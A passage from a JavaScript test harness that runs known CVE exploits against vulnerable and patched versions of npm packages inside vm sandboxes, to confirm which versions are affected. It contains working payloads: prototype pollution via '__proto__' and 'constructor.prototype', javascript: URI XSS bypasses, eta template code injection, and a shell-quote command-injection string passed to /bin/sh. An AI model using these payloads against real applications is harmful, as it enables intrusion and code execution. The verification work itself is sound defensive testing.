        const idxSrc = fs.readFileSync(path.join(cacheDir, idxPath), 'utf8');
        const escSrc = fs.readFileSync(path.join(cacheDir, escPath), 'utf8');
        const ctx = vm.createContext({ console, Buffer, process: { env: {}, versions: { node: '22.0.0' }, cwd: () => '/' } });
        return vm.runInContext(`
          const sources = { './escape': ${JSON.stringify(escSrc)} };
          const cache = Object.create(null);
          function require(name) {
            if (name === 'crypto') return { randomBytes: (n) => Buffer.alloc(n) };
            if (name === 'fs') return { readFileSync: () => '' };
            if (name === 'path') return { join: (...a) => a.join('/'), resolve: (...a) => a.join('/') };
            if (name === 'util') return { format: (...a) => a.join(' ') };
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', sources[name])(require, m, m.exports);
            return m.exports;
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(idxSrc)})(require, m, m.exports);
          m.exports.merge({}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0], this.bundles[1]);
      const p = runPair(this.bundles[2], this.bundles[3]);
      if (v.polluted !== 'PWNED') return 'hoek 4.2.0 did not trigger CVE-2018-3728 in V8';
      if (p.polluted !== null) return 'hoek 4.2.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-serialize-javascript',
    bundles: [
      'cve-ab/serialize-javascript-2.1.0.js',
      'cve-ab/serialize-javascript-2.1.1.js',
      'cve-ab/randombytes-2.1.0.js',
    ],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const rbSrc = fs.readFileSync(path.join(cacheDir, 'cve-ab/randombytes-2.1.0.js'), 'utf8');
        const ctx = vm.createContext({ console, Buffer });
        return vm.runInContext(`
          const cache = Object.create(null);
          function require(name) {
            if (name === 'crypto') return { randomBytes: (n) => Buffer.alloc(n, 7) };
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', ${JSON.stringify(rbSrc)})(require, m, m.exports);
            return m.exports;
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(src)})(require, m, m.exports);
          const out = m.exports({ re: new RegExp('<!--<script>alert(1)</script>') });
          ({ out, hasRawScript: out.indexOf('<script>') !== -1, hasRawDelims: /[<>/]/.test(out) });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (!v.hasRawScript || !v.hasRawDelims) {
        return 'serialize-javascript 2.1.0 did not emit raw unescaped <script> / HTML delimiters (CVE-2019-16769): ' + v.out;
      }
      if (p.hasRawScript || p.hasRawDelims) {
        return 'serialize-javascript 2.1.1 unexpectedly emitted raw <, >, or /: ' + p.out;
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-object-path-str',
    bundles: ['cve-ab/object-path-0.11.4.js', 'cve-ab/object-path-0.11.5.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          let threw = false;
          try {
            m.exports.withInheritedProps.set({}, '__proto__.polluted', 'PWNED');
          } catch (e) {
            threw = true;
          }
          ({ polluted: ({}).polluted || null, threw });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'object-path 0.11.4 did not trigger CVE-2020-15256 in V8';
      if (p.polluted !== null) return 'object-path 0.11.5 unexpectedly polluted Object.prototype via string path in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-object-path-json',
    bundles: ['cve-ab/object-path-0.11.5.js', 'cve-ab/object-path-0.11.8.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          let threw = false;
          try {
            m.exports.withInheritedProps.set({}, JSON.parse('[["__proto__"],"polluted"]'), 'PWNED');
          } catch (e) {
            threw = true;
          }
          ({ polluted: ({}).polluted || null, threw });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'object-path 0.11.5 did not trigger CVE-2021-3805 non-string bypass in V8';
      if (p.polluted !== null || !p.threw) return 'object-path 0.11.8 did not block non-string array bypass in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-set-value-2x',
    bundles: [
      'cve-ab/set-value-2.0.0.js',
      'cve-ab/set-value-2.0.1.js',
      'cve-ab/split-string-3.1.0.js',
      'cve-ab/extend-shallow-2.0.1.js',
      'cve-ab/is-plain-object-2.0.4.js',
      'cve-ab/is-extendable-0.1.1.js',
      'cve-ab/isobject-3.0.1.js',
    ],
    run(cacheDir) {
      const runPair = (svPath) => {
        const mods = {
          'split-string': fs.readFileSync(path.join(cacheDir, 'cve-ab/split-string-3.1.0.js'), 'utf8'),
          'extend-shallow': fs.readFileSync(path.join(cacheDir, 'cve-ab/extend-shallow-2.0.1.js'), 'utf8'),
          'is-plain-object': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-plain-object-2.0.4.js'), 'utf8'),
          'is-extendable': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-extendable-0.1.1.js'), 'utf8'),
          'isobject': fs.readFileSync(path.join(cacheDir, 'cve-ab/isobject-3.0.1.js'), 'utf8'),
          'set-value': fs.readFileSync(path.join(cacheDir, svPath), 'utf8'),
        };
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const mods = ${JSON.stringify(mods)};
          const cache = Object.create(null);
          function require(name) {
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', mods[name])(require, m, m.exports);
            return m.exports;
          }
          require('set-value')({}, '__proto__.polluted', 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'set-value 2.0.0 did not trigger CVE-2019-10747 in V8';
      if (p.polluted !== null) return 'set-value 2.0.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-dset',
    bundles: ['cve-ab/dset-2.0.1.js', 'cve-ab/dset-3.1.2.js'],
    run(cacheDir) {
      const runPair = (bundlePath, namedExport) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          const fn = ${namedExport ? 'm.exports.dset' : 'm.exports'};
          fn({}, '__proto__.polluted', 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0], false);
      const p = runPair(this.bundles[1], true);
      if (v.polluted !== 'PWNED') return 'dset 2.0.1 did not trigger CVE-2020-28277 in V8';
      if (p.polluted !== null) return 'dset 3.1.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-pathval',
    bundles: ['cve-ab/pathval-1.1.0.js', 'cve-ab/pathval-1.1.1.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.setPathValue({}, '__proto__.polluted', 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'pathval 1.1.0 did not trigger CVE-2020-7751 in V8';
      if (p.polluted !== null) return 'pathval 1.1.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-mpath',
    bundles: [
      'cve-ab/mpath-0.5.0.js',
      'cve-ab/mpath-0.5.0-lib.js',
      'cve-ab/mpath-0.5.1.js',
      'cve-ab/mpath-0.5.1-lib.js',
    ],
    run(cacheDir) {
      const runPair = (idxPath, libPath) => {
        const idxSrc = fs.readFileSync(path.join(cacheDir, idxPath), 'utf8');
        const libSrc = fs.readFileSync(path.join(cacheDir, libPath), 'utf8');
        const ctx = vm.createContext({ console });
        ctx.global = ctx;
        return vm.runInContext(`
          const cache = Object.create(null);
          function require(name) {
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', ${JSON.stringify(libSrc)})(require, m, m.exports);
            return m.exports;
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(idxSrc)})(require, m, m.exports);
          m.exports.set('constructor.prototype.polluted', 'PWNED', {});
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0], this.bundles[1]);
      const p = runPair(this.bundles[2], this.bundles[3]);
      if (v.polluted !== 'PWNED') return 'mpath 0.5.0 did not trigger CVE-2018-16490 constructor.prototype bypass in V8';
      if (p.polluted !== null) return 'mpath 0.5.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-property-expr',
    bundles: ['cve-ab/property-expr-2.0.2.js', 'cve-ab/property-expr-2.0.3.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.setter('__proto__.polluted')({}, 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'property-expr 2.0.2 did not trigger CVE-2020-7706 in V8';
      if (p.polluted !== null) return 'property-expr 2.0.3 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-tough-cookie',
    bundles: [
      'cve-ab/tough-cookie-4.1.2-memstore.js',
      'cve-ab/tough-cookie-4.1.2-store.js',
      'cve-ab/tough-cookie-4.1.2-permuteDomain.js',
      'cve-ab/tough-cookie-4.1.2-pathMatch.js',
      'cve-ab/tough-cookie-4.1.2-utilHelper.js',
      'cve-ab/tough-cookie-4.1.2-pubsuffix-psl.js',
      'cve-ab/tough-cookie-4.1.3-memstore.js',
      'cve-ab/tough-cookie-4.1.3-store.js',
      'cve-ab/tough-cookie-4.1.3-permuteDomain.js',
      'cve-ab/tough-cookie-4.1.3-pathMatch.js',
      'cve-ab/tough-cookie-4.1.3-utilHelper.js',
      'cve-ab/tough-cookie-4.1.3-pubsuffix-psl.js',
      'cve-ab/universalify-0.2.0.js',
      'cve-ab/psl-1.9.0.min.js',
    ],
    run(cacheDir) {
      const runVer = (ver) => {
        const files = {
          'node_modules/tough-cookie/index.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-memstore.js`), 'utf8'),
          'node_modules/tough-cookie/store.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-store.js`), 'utf8'),
          'node_modules/tough-cookie/permuteDomain.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-permuteDomain.js`), 'utf8'),
          'node_modules/tough-cookie/pathMatch.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-pathMatch.js`), 'utf8'),
          'node_modules/tough-cookie/utilHelper.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-utilHelper.js`), 'utf8'),
          'node_modules/tough-cookie/pubsuffix-psl.js': fs.readFileSync(path.join(cacheDir, `cve-ab/tough-cookie-${ver}-pubsuffix-psl.js`), 'utf8'),
          'node_modules/universalify/index.js': fs.readFileSync(path.join(cacheDir, 'cve-ab/universalify-0.2.0.js'), 'utf8'),
          'node_modules/psl/index.js': fs.readFileSync(path.join(cacheDir, 'cve-ab/psl-1.9.0.min.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console, Buffer, URL, URLSearchParams, process: { env: {}, argv: ['node', 'app.js'] } });
        const cache = Object.create(null);
        const req = (from, spec) => {
          if (spec === 'util' || spec === 'node:util') return require('util');
          let target = (spec.startsWith('./') || spec.startsWith('../'))
            ? path.posix.normalize(path.posix.join(path.posix.dirname(from), spec))
            : ('node_modules/' + spec + '/index.js');
          if (!files[target] && files[target + '.js']) target += '.js';
          if (cache[target]) return cache[target].exports;
          const mod = { exports: {} };
          cache[target] = mod;
          vm.runInContext('(function(require, module, exports){' + files[target] + '\n})', ctx, { filename: target, timeout: 3000 })((s) => req(target, s), mod, mod.exports);
          return mod.exports;
        };
        return vm.runInContext(`(function(require){
          const { MemoryCookieStore } = require('tough-cookie');
          const store = new MemoryCookieStore();
          store.putCookie({ domain: '__proto__', path: '/polluted', key: 'cmd', value: 'PWNED' }, () => {});
          return { polluted: (({})['/polluted'] && ({})['/polluted'].cmd && ({})['/polluted'].cmd.value) || null };
        })`, ctx, { timeout: 3000 })((s) => req('app.js', s));
      };
      const v = runVer('4.1.2');
      const p = runVer('4.1.3');
      if (v.polluted !== 'PWNED') return 'tough-cookie 4.1.2 did not trigger CVE-2023-26136 in V8';
      if (p.polluted !== null) return 'tough-cookie 4.1.3 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-json-pointer',
    bundles: ['cve-ab/json-pointer-0.6.0.js', 'cve-ab/json-pointer-0.6.1.js', 'cve-ab/foreach-2.0.5.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const feSrc = fs.readFileSync(path.join(cacheDir, 'cve-ab/foreach-2.0.5.js'), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const mFe = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(feSrc)})(mFe, mFe.exports);
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(src)})((s) => s === 'foreach' ? mFe.exports : null, m, m.exports);
          try { m.exports.set({}, '/__proto__/polluted', 'PWNED'); } catch (e) {}
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'json-pointer 0.6.0 did not trigger CVE-2021-23820 in V8';
      if (p.polluted !== null) return 'json-pointer 0.6.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-json8-merge-patch',
    bundles: ['cve-ab/json8-merge-patch-1.0.1-apply.js', 'cve-ab/json8-merge-patch-1.0.3-apply.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          try { m.exports({}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}')); } catch (e) {}
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'json8-merge-patch 1.0.1 did not trigger CVE-2020-7768 in V8';
      if (p.polluted !== null) return 'json8-merge-patch 1.0.3 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-assign-deep',
    bundles: [
      'cve-ab/assign-deep-0.4.7.js',
      'cve-ab/assign-deep-0.4.8.js',
      'cve-ab/assign-symbols-1.0.0.js',
      'cve-ab/is-primitive-3.0.1.js',
      'cve-ab/kind-of-6.0.3.js',
    ],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const depSrcs = {
          'assign-symbols': fs.readFileSync(path.join(cacheDir, 'cve-ab/assign-symbols-1.0.0.js'), 'utf8'),
          'is-primitive': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-primitive-3.0.1.js'), 'utf8'),
          'kind-of': fs.readFileSync(path.join(cacheDir, 'cve-ab/kind-of-6.0.3.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console, Buffer });
        return vm.runInContext(`
          const deps = ${JSON.stringify(depSrcs)};
          const mods = {};
          const req = (s) => {
            if (mods[s]) return mods[s].exports;
            const dm = { exports: {} };
            mods[s] = dm;
            new Function('require', 'module', 'exports', deps[s])(req, dm, dm.exports);
            return dm.exports;
          };
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(src)})(req, m, m.exports);
          try { m.exports({}, JSON.parse('{"constructor":{"prototype":{"polluted":"PWNED"}}}')); } catch (e) {}
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'assign-deep 0.4.7 did not trigger CVE-2019-10747 in V8';
      if (p.polluted !== null) return 'assign-deep 0.4.8 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-nestie',
    bundles: ['cve-ab/nestie-1.0.0.js', 'cve-ab/nestie-1.0.2.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.nestie({ '__proto__.polluted': 'PWNED', 'constructor.prototype.polluted2': 'PWNED2' });
          ({ p1: ({}).polluted || null, p2: ({}).polluted2 || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.p1 !== 'PWNED' || v.p2 !== 'PWNED2') return 'nestie 1.0.0 did not trigger CVE-2021-25947 in V8';
      if (p.p1 !== null || p.p2 !== null) return 'nestie 1.0.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-just-extend',
    bundles: ['cve-ab/just-extend-4.0.0.js', 'cve-ab/just-extend-4.1.1.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports(true, {}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'just-extend 4.0.0 did not trigger CVE-2021-25945 in V8';
      if (p.polluted !== null) return 'just-extend 4.1.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-just-safe-set',
    bundles: ['cve-ab/just-safe-set-2.2.1.js', 'cve-ab/just-safe-set-2.2.2.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          try { m.exports({}, '__proto__.polluted', 'PWNED'); } catch (e) {}
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'just-safe-set 2.2.1 did not trigger CVE-2021-25943 in V8';
      if (p.polluted !== null) return 'just-safe-set 2.2.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-yargs-parser',
    bundles: [
      'cve-ab/yargs-parser-18.1.0.js',
      'cve-ab/yargs-parser-18.1.0-tok.js',
      'cve-ab/yargs-parser-18.1.2.js',
      'cve-ab/yargs-parser-18.1.2-tok.js',
      'cve-ab/camelcase-5.3.1.js',
      'cve-ab/decamelize-1.2.0.js',
    ],
    run(cacheDir) {
      const camelSrc = fs.readFileSync(path.join(cacheDir, 'cve-ab/camelcase-5.3.1.js'), 'utf8');
      const decamelSrc = fs.readFileSync(path.join(cacheDir, 'cve-ab/decamelize-1.2.0.js'), 'utf8');
      const runVer = (mainPath, tokPath) => {
        const mainSrc = fs.readFileSync(path.join(cacheDir, mainPath), 'utf8');
        const tokSrc = fs.readFileSync(path.join(cacheDir, tokPath), 'utf8');
        const ctx = vm.createContext({ console, process: { argv: ['node', 'app.js'] } });
        return vm.runInContext(`
          const loadCjs = (code, req) => {
            const m = { exports: {} };
            new Function('module', 'exports', 'require', code)(m, m.exports, req);
            return m.exports;
          };
          const camelMod = loadCjs(${JSON.stringify(camelSrc)}, () => ({}));
          const decamelMod = loadCjs(${JSON.stringify(decamelSrc)}, () => ({}));
          const tokMod = loadCjs(${JSON.stringify(tokSrc)}, () => ({}));
          const req = (id) => {
            if (id === './lib/tokenize-arg-string') return tokMod;
            if (id === 'camelcase') return camelMod;
            if (id === 'decamelize') return decamelMod;
            if (id === 'path') return { basename: s => s, resolve: s => s };
            if (id === 'util') return { format: s => s };
            throw new Error('unexpected require: ' + id);
          };
          const parse = loadCjs(${JSON.stringify(mainSrc)}, req);
          parse(['--foo.__proto__.polluted=PWNED']);
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer('cve-ab/yargs-parser-18.1.0.js', 'cve-ab/yargs-parser-18.1.0-tok.js');
      const p = runVer('cve-ab/yargs-parser-18.1.2.js', 'cve-ab/yargs-parser-18.1.2-tok.js');
      if (v.polluted !== 'PWNED') return 'yargs-parser 18.1.0 did not trigger CVE-2020-7608 in V8';
      if (p.polluted !== null) return 'yargs-parser 18.1.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-serialize-javascript-3',
    bundles: [
      'cve-ab/serialize-javascript-3.0.0.js',
      'cve-ab/serialize-javascript-3.1.0.js',
      'cve-ab/randombytes-2.1.0.js',
    ],
    run(cacheDir) {
      const s300 = fs.readFileSync(path.join(cacheDir, 'cve-ab/serialize-javascript-3.0.0.js'), 'utf8');
      const s310 = fs.readFileSync(path.join(cacheDir, 'cve-ab/serialize-javascript-3.1.0.js'), 'utf8');
      const ctx300 = vm.createContext({ console });
      const v300 = vm.runInContext(`
        Math.random = () => 0.123456789;
        const m = { exports: {} };
        new Function('module', 'exports', ${JSON.stringify(s300)})(m, m.exports);
        const uid = Math.floor(0.123456789 * 0x10000000000).toString(16);
        const inp = { a: 'x"@__R-' + uid + '-0__@', re: /x/ };
        const out = m.exports(inp);
        let brokeOut = false;
        try { eval('(' + out + ')'); } catch (e) { brokeOut = true; }
        ({ out, brokeOut });
      `, ctx300, { timeout: 3000 });
      const ctx310 = vm.createContext({ console, Buffer });
      const v310 = vm.runInContext(`
        const fakeRandomBytes = (n) => Buffer.alloc(n, 7);
        const m = { exports: {} };
        new Function('module', 'exports', 'require', ${JSON.stringify(s310)})(m, m.exports, (id) => {
          if (id === 'randombytes') return fakeRandomBytes;
          throw new Error('unexpected require: ' + id);
        });
        const uid = '7777777777777777';
        const inp = { a: 'x"@__R-' + uid + '-0__@', re: /x/ };
        const out = m.exports(inp);
        let parsedA = null;
        try { parsedA = eval('(' + out + ')').a; } catch (e) { parsedA = 'ERR:' + e.message; }
        ({ out, ok: parsedA === inp.a });
      `, ctx310, { timeout: 3000 });
      if (!v300.brokeOut) return 'serialize-javascript 3.0.0 did not trigger CVE-2020-7660 escaped-placeholder breakout in V8';
      if (!v310.ok) return 'serialize-javascript 3.1.0 did not preserve escaped placeholder safely in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-sanitize-url-5-vs-6',
    bundles: ['cve-ab/sanitize-url-5.0.2.js', 'cve-ab/sanitize-url-6.0.0.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          ({ out: m.exports.sanitizeUrl('&#106;avascript:alert(1)') });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.out !== '&#106;avascript:alert(1)') return 'sanitize-url 5.0.2 did not pass HTML-entity javascript: URI in V8';
      if (p.out !== 'about:blank') return 'sanitize-url 6.0.0 did not block HTML-entity javascript: URI in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-sanitize-url-6-vs-7',
    bundles: [
      'cve-ab/sanitize-url-6.0.0.js',
      'cve-ab/sanitize-url-7.1.1.js',
      'cve-ab/sanitize-url-7.1.1-constants.js',
    ],
    run(cacheDir) {
      const s6 = fs.readFileSync(path.join(cacheDir, this.bundles[0]), 'utf8');
      const s7 = fs.readFileSync(path.join(cacheDir, this.bundles[1]), 'utf8');
      const c7 = fs.readFileSync(path.join(cacheDir, this.bundles[2]), 'utf8');
      const ctx6 = vm.createContext({ console });
      const v6 = vm.runInContext(`
        const m = { exports: {} };
        new Function('module', 'exports', ${JSON.stringify(s6)})(m, m.exports);
        ({
          nullByte: m.exports.sanitizeUrl('&\\u0000#106;avascript:alert(1)'),
          namedColon: m.exports.sanitizeUrl('javascript&colon;alert(1)'),
        });
      `, ctx6, { timeout: 3000 });
      const ctx7 = vm.createContext({ console, URL });
      const v7 = vm.runInContext(`
        const mc = { exports: {} };
        new Function('module', 'exports', ${JSON.stringify(c7)})(mc, mc.exports);
        const m = { exports: {} };
        new Function('module', 'exports', 'require', ${JSON.stringify(s7)})(m, m.exports, (id) => {
          if (id === './constants') return mc.exports;
          throw new Error('unexpected require: ' + id);
        });
        ({
          nullByte: m.exports.sanitizeUrl('&\\u0000#106;avascript:alert(1)'),
          namedColon: m.exports.sanitizeUrl('javascript&colon;alert(1)'),
          htmlAttrBreakout: m.exports.sanitizeUrl('/" onclick="alert(1)'),
        });
      `, ctx7, { timeout: 3000 });
      if (v6.nullByte === 'about:blank' || v6.namedColon === 'about:blank') {
        return 'sanitize-url 6.0.0 unexpectedly blocked null-byte/named-colon bypass in V8';
      }
      if (v7.nullByte !== 'about:blank' || v7.namedColon !== 'about:blank') {
        return 'sanitize-url 7.1.1 did not block null-byte/named-colon bypass in V8';
      }
      if (v7.htmlAttrBreakout !== '/" onclick="alert(1)') {
        return 'sanitize-url 7.1.1 unexpectedly escaped HTML attribute quotes in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-eta',
    bundles: ['cve-ab/eta-1.14.2.js', 'cve-ab/eta-2.0.0.js'],
    run(cacheDir) {
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          globalThis.__PWN = null;
          const fakeFs = { existsSync: () => true, readFileSync: () => '<p><%= it.name %></p>' };
          const fakePath = {
            resolve: (...xs) => xs.join('/'),
            dirname: (p) => p.split('/').slice(0, -1).join('/') || '.',
            extname: (p) => { const i = p.lastIndexOf('.'); return i >= 0 ? p.slice(i) : ''; },
            join: (...xs) => xs.join('/'),
          };
          const m = { exports: {} };
          new Function('module', 'exports', 'require', ${JSON.stringify(src)})(m, m.exports, (id) => {
            if (id === 'fs') return fakeFs;
            if (id === 'path') return fakePath;
            throw new Error('unexpected require: ' + id);
          });
          m.exports.configure({ views: '/srv/views' });
          const payload = JSON.parse('{"name":"Alice","varName":"it,a,b,c=(globalThis.__PWN=42)"}');
          let rendered = null;
          let err = null;
          try {
            m.exports.renderFile('welcome.eta', payload, (e, h) => { err = e; rendered = h; });
          } catch (e) { err = String(e); }
          ({ pwn: globalThis.__PWN, rendered, err: err ? String(err) : null });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (v.pwn !== 42) return 'eta 1.14.2 did not execute injected varName code via renderFile in V8';
      if (p.pwn !== null || p.rendered !== '<p>Alice</p>' || p.err !== null) {
        return 'eta 2.0.0 did not ignore attacker varName or failed to render safely in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-shell-quote',
    bundles: ['cve-ab/shell-quote-1.7.2.js', 'cve-ab/shell-quote-1.7.3.js'],
    run(cacheDir) {
      const payload = '`:`echo$IFS+CVE_2021_42740_RCE+``::';
      const runVer = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        const cmd = vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.quote(['echo', ${JSON.stringify(payload)}]);
        `, ctx, { timeout: 3000 });
        const r = cp.spawnSync('/bin/sh', ['-c', cmd], { encoding: 'utf8', timeout: 3000 });
        return { cmd, status: r.status, stdout: (r.stdout || '').trim(), stderr: (r.stderr || '').trim() };
      };
